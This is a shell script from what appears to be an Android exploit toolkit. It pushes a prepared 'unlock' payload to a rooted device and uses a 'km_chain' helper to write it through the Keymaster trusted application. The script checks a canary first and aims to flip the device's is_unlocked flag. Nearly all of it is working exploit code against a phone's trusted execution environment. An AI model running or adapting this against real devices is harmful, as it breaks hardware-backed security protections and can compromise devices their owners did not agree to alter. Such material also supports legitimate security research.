#!/bin/sh
# Write the one-byte unlock payload through the Keymaster TA and verify it.
set -e

ROOT=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
. "$ROOT/lib/common.sh"

need_device
need_root
push_bins

if [ ! -f "$ROOT/state/chain.env" ] || [ ! -f "$ROOT/state/base.bin" ] || [ ! -f "$ROOT/state/unlock.bin" ]; then
    echo "run ./read_chain.sh read and ./unlock_0d.sh first" >&2
    exit 1
fi
. "$ROOT/state/chain.env"

echo "[*] checking the TA is still the one that was read"
python3 "$ROOT/lib/scan.py" --check-canary "$C"

$ADB push "$ROOT/state/base.bin" /data/local/tmp/base.bin >/dev/null
$ADB push "$ROOT/state/unlock.bin" /data/local/tmp/unlock.bin >/dev/null
$ADB shell 'chmod 644 /data/local/tmp/base.bin /data/local/tmp/unlock.bin'

result=$(rroot "/data/local/tmp/km_chain --base $B --canary $C --fp $F write /data/local/tmp/base.bin /data/local/tmp/unlock.bin")
printf '%s\n' "$result"

case "$result" in
    *"Write path accepted"*) ;;
    *)
        echo "[-] the write did not report acceptance; do not retry blindly" >&2
        exit 1
        ;;
esac

echo "[*] run ./read_chain.sh verify to confirm is_unlocked=1"
